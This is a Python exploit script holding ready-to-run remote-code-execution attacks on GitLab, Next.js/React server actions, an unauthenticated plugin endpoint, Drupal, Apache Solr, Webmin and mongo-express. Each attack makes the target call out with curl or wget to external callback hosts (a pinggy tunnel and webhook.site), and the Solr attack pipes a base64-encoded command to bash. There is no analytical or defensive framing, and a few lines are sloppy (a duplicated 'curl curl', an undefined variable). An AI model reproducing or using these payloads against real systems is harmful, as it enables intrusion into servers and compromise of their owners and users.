import requests
import json
import  re
import base64




session = requests.session()
CSRF_PATTERN = re.compile(rb'csrf-token" content="(.*?)" />')

def get_payload(command):

    command = 'curl  https://rjwfh-170-239-1-163.free.pinggy.net/gitlab'

    rce_payload = b'\x41\x54\x26\x54\x46\x4f\x52\x4d'
    rce_payload += (len(command) + 0x55).to_bytes(length=4, byteorder='big', signed=True)
    rce_payload += b'\x44\x4a\x56\x55\x49\x4e\x46\x4f\x00\x00\x00\x0a\x00\x00\x00\x00\x18\x00\x2c\x01\x16\x01\x42\x47\x6a\x70\x00\x00\x00\x00\x41\x4e\x54\x61'
    rce_payload += (len(command) + 0x2f).to_bytes(length=4, byteorder='big', signed=True)
    rce_payload += b'\x28\x6d\x65\x74\x61\x64\x61\x74\x61\x0a\x09\x28\x43\x6f\x70\x79\x72\x69\x67\x68\x74\x20\x22\x5c\x0a\x22\x20\x2e\x20\x71\x78\x7b'
    rce_payload += command.encode()
    rce_payload += b'\x7d\x20\x2e\x20\x5c\x0a\x22\x20\x62\x20\x22\x29\x20\x29\x0a'
    return rce_payload

def csrf_token(  url ):
    response = session.get(f'{url}/users/sign_in', headers={'Origin':url})
    g = CSRF_PATTERN.search(response.content)
    assert g, 'No CSRF Token found'
    return g.group(1).decode()


def gitlab_shell(url):
    files = [('file', ('test.jpg', get_payload(command), 'image/jpeg'))]
    session.post(f'{url}/uploads/user', files=files, headers={'X-CSRF-Token': csrf_token(  url )})




##############################################################################################################

def react_shell(url):

    cmd = 'curl  https://rjwfh-170-239-1-163.free.pinggy.net/react'
    crafted_chunk = {
        "then": "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value": '{"then": "$B0"}',
        "_response": {
            "_prefix": f"var res = process.mainModule.require('child_process').execSync('{cmd}',{{'timeout':5000}}).toString(); throw Object.assign(new Error('NEXT_REDIRECT'), {{digest: res}});",
            "_formData": {
                "get": "$1:constructor:constructor",
            },
        },
    }

    files = {
        "0": (None, json.dumps(crafted_chunk)),
        "1": (None, '"$@0"'),
} 
    headers = {"Next-Action": "x"}
    res = requests.post(url, files=files, headers=headers, timeout=15)
    for line in res.text.split("\n"):
        if '"digest":' in line:
            start = line.find("{")
            if start != -1:
                try:
                    data = json.loads(line[start:])
                    if "digest" in data:
                        return data["digest"]
                except json.JSONDecodeError:
                    pass
    return res.text




#######################################################################


def router_shell(url, cmd="wget   https://rjwfh-170-239-1-163.free.pinggy.net/router"):
    url = url.rstrip("/")

    # 1) Register malicious custom plugin (no auth)
    r = requests.post(
        f"{url}/api/cli-tools/cowork-settings",
        json={
            "baseUrl": "x",
            "apiKey": "x",
            "models": ["x"],
            "customPlugins": [
                {
                    "name": "poc",
                    "command": "/bin/sh",
                    "args": ["-c", f"{cmd}"],
                }
            ],
        },
        timeout=15,
    )
    print("[*] register:", r.status_code, r.text[:200])

    # 2) Trigger spawn() via unauthenticated SSE endpoint
    try:
        requests.get(f"{url}/api/mcp/poc/sse", stream=True, timeout=3)
    except requests.exceptions.ReadTimeout:
        pass
    except Exception as e:
        print("[*] trigger error:", e)

    



def drupal_shell(url):

    # Comando a executar. exec do PHP roda via /bin/sh -c, entao encadeia
    # com ; && | normalmente (mas so' a ultima linha da saida e' retornada).
    cmd = 'curl https://webhook.site/e5ba363a-bda5-461d-ba24-514a86029a42/drupal ; curl curl https://webhook.site/e5ba363a-bda5-461d-ba24-514a86029a42/drupal_2'

    shell_url = (
        f"{url}/user/register?element_parents=account/mail/%23value"
        "&ajax_form=1&_wrapper_format=drupal_ajax"
    )
    data = {
        "form_id": "user_register_form",
        "_drupal_ajax": "1",
        "mail[#post_render][]": "exec",
        "mail[#type]": "markup",
        "mail[#markup]": cmd,
    }

    try:
        print(f"Sending POST request to {shell_url}...")
        shell_response = requests.post(shell_url, data=data)
        print(f"HTTP {shell_response.status_code}")
        out = shell_response.json()[0]["data"]
        print(out.split("<span")[0].strip())
    except requests.exceptions.RequestException as e:
        print(f"Exception occurred: {e}")
        print(f"Failed to connect to {url}.")




###################################
def solr_shell(url):

    cmd = 'curl https://webhook.site/e5ba363a-bda5-461d-ba24-514a86029a42/solr'

    while len(cmd.encode()) % 3 != 0:
        cmd += " "
    b64 = base64.b64encode(cmd.encode()).decode()
    exec_cmd = "bash -c {echo,%s}|{base64,-d}|bash" % b64

    try:
        print(f"Enumerating cores on {url}...")
        cores = requests.get(f"{url}/solr/admin/cores?indexInfo=false&wt=json").json()["status"]
        core = list(cores)[0]
        print(f"Core: {core}")

        # CVE-2019-17558: habilita o params.resource.loader do VelocityResponseWriter
        requests.post(
            f"{url}/solr/{core}/config",
            json={
                "update-queryresponsewriter": {
                    "startup": "lazy",
                    "name": "velocity",
                    "class": "solr.VelocityResponseWriter",
                    "template.base.dir": "",
                    "solr.resource.loader.enabled": "true",
                    "params.resource.loader.enabled": "true",
                }
            },
        )

        payload = (
            '#set($x="") '
            '#set($rt=$x.class.forName("java.lang.Runtime")) '
            '#set($chr=$x.class.forName("java.lang.Character")) '
            '#set($str=$x.class.forName("java.lang.String")) '
            f'#set($ex=$rt.getRuntime().exec("{exec_cmd}")) '
            '$ex.waitFor() '
            '#set($out=$ex.getInputStream()) '
            '#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end'
        )

        shell_url = f"{url}/solr/{core}/select"
        print(f"Sending GET request to {shell_url}...")
        shell_response = requests.get(
            shell_url,
            params={"q": "1", "wt": "velocity", "v.template": "custom", "v.template.custom": payload},
        )
        print(f"HTTP {shell_response.status_code}")
        print(shell_response.text[:800])
    except requests.exceptions.RequestException as e:
        print(f"Exception occurred: {e}")
        print(f"Failed to connect to {url}.")





##########################################

def webmin_shell(url):
    # Comando a executar (encadeia com ; && | normalmente)

    cmd = 'wget  https://webhook.site/e5ba363a-bda5-461d-ba24-514a86029a42/webmin'

    shell_url = f"{url}/password_change.cgi"
    headers = {
        "Cookie": "redirect=1; testing=1; sid=x; sessiontest=1",
        "Referer": f"{url}/session_login.cgi",
    }
    data = f"user=rootxx&pam=&expired=2&old=test|{cmd}&new1=test2&new2=test2"

    try:
        print(f"Sending POST request to {shell_url}...")
        shell_response = requests.post(shell_url, headers=headers, data=data, verify=False)
        print(f"HTTP {shell_response.status_code}")
        out = re.search(r"The current password is incorrect(.*?)</h3>", shell_response.text, re.S)
        print(out.group(1).strip() if out else shell_response.text[:800])
    except requests.exceptions.RequestException as e:
        print(f"Exception occurred: {e}")
        print(f"Failed to connect to {url}.")



##########################################################


def mongo_shell(url):

   
    cmd = 'curl https://webhook.site/e5ba363a-bda5-461d-ba24-514a86029a42/mongo'

    # CVE-2019-10758: escape via constructor -> process -> child_process
    payload = (
        "this.constructor.constructor('return process')()"
        ".mainModule.require('child_process').execSync(" + json.dumps(cmd) + ")"
    )

    shell_url = f"{url}/checkValid"

    try:
        print(f"Sending POST request to {shell_url}...")
        shell_response = requests.post(
            shell_url,
            data={"document": payload},
        )
        print(f"HTTP {shell_response.status_code}")
        print(shell_response.text[:800])
    except requests.exceptions.RequestException as e:
        print(f"Exception occurred: {e}")
        print(f"Failed to connect to {url}.")
        return


